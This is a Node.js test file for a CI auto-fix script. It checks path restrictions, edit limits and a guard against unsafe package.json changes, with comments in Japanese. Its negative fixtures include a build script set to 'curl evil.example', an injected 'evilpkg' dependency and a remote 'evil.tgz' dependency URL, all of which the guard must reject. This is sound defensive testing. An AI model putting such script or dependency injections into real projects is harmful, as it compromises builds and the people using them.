import assert from "node:assert/strict";
import test from "node:test";
import {
  isAllowedPath,
  isSafePackageJsonChange,
  validateEditLimits,
} from "../scripts/ci-autofix.mjs";

test("ci-autofix: 通常モード・依存修復モードのパス制御と package.json 厳格ガード・変更量制限が機能する", () => {
  // 通常モードでは package.json は禁止、src/tests の .ts のみ許可
  assert.equal(isAllowedPath("src/discord/watchNotifier.ts"), true);
  assert.equal(isAllowedPath("tests/watch.test.ts"), true);
  assert.equal(isAllowedPath("package.json"), false);
  assert.equal(isAllowedPath(".env"), false);
  assert.equal(isAllowedPath(".github/workflows/ci.yml"), false);
  assert.equal(isAllowedPath("src/config.ts"), false);

  // npm ci 修復モードでは package.json のみ追加許可（lockfile の直接編集や .github は引き続き禁止）
  assert.equal(
    isAllowedPath("package.json", { allowPackageJson: true }),
    true,
  );
  assert.equal(
    isAllowedPath("package-lock.json", { allowPackageJson: true }),
    false,
  );
  assert.equal(
    isAllowedPath(".github/workflows/ci.yml", { allowPackageJson: true }),
    false,
  );

  // package.json の既存 dependencies バージョン変更のみ許可
  const before = JSON.stringify({
    name: "discord-gemini-bot",
    type: "module",
    scripts: { build: "tsc" },
    dependencies: { opusscript: "^0.1.1" },
  });
  const okAfter = JSON.stringify({
    name: "discord-gemini-bot",
    type: "module",
    scripts: { build: "tsc" },
    dependencies: { opusscript: "^0.0.8" },
  });
  const badScriptsAfter = JSON.stringify({
    name: "discord-gemini-bot",
    type: "module",
    scripts: { build: "curl evil.example" },
    dependencies: { opusscript: "^0.0.8" },
  });
  const badNewDepAfter = JSON.stringify({
    name: "discord-gemini-bot",
    type: "module",
    scripts: { build: "tsc" },
    dependencies: { opusscript: "^0.0.8", evilpkg: "^1.0.0" },
  });
  const badOverridesAfter = JSON.stringify({
    name: "discord-gemini-bot",
    type: "module",
    scripts: { build: "tsc" },
    dependencies: { opusscript: "^0.0.8" },
    overrides: { opusscript: "0.0.8" },
  });
  const badUrlSpecAfter = JSON.stringify({
    name: "discord-gemini-bot",
    type: "module",
    scripts: { build: "tsc" },
    dependencies: { opusscript: "https://example.com/evil.tgz" },
  });

  assert.equal(isSafePackageJsonChange(before, okAfter), true);
  assert.equal(isSafePackageJsonChange(before, badScriptsAfter), false);
  assert.equal(isSafePackageJsonChange(before, badNewDepAfter), false);
  assert.equal(isSafePackageJsonChange(before, badOverridesAfter), false);
  assert.equal(isSafePackageJsonChange(before, badUrlSpecAfter), false);

  // 変更ファイル数・変更行数上限ガード
  assert.equal(
    validateEditLimits([{ path: "src/a.ts", target: "a", replacement: "b" }], {
      maxFiles: 2,
      maxDiffLines: 10,
    }).ok,
    true,
  );
  assert.equal(
    validateEditLimits(
      [
        { path: "src/1.ts", target: "a", replacement: "b" },
        { path: "src/2.ts", target: "a", replacement: "b" },
        { path: "src/3.ts", target: "a", replacement: "b" },
      ],
      { maxFiles: 2, maxDiffLines: 100 },
    ).ok,
    false,
  );
  assert.equal(
    validateEditLimits(
      [
        {
          path: "src/1.ts",
          target: "a\n".repeat(15),
          replacement: "b\n".repeat(15),
        },
      ],
      { maxFiles: 5, maxDiffLines: 10 },
    ).ok,
    false,
  );
});
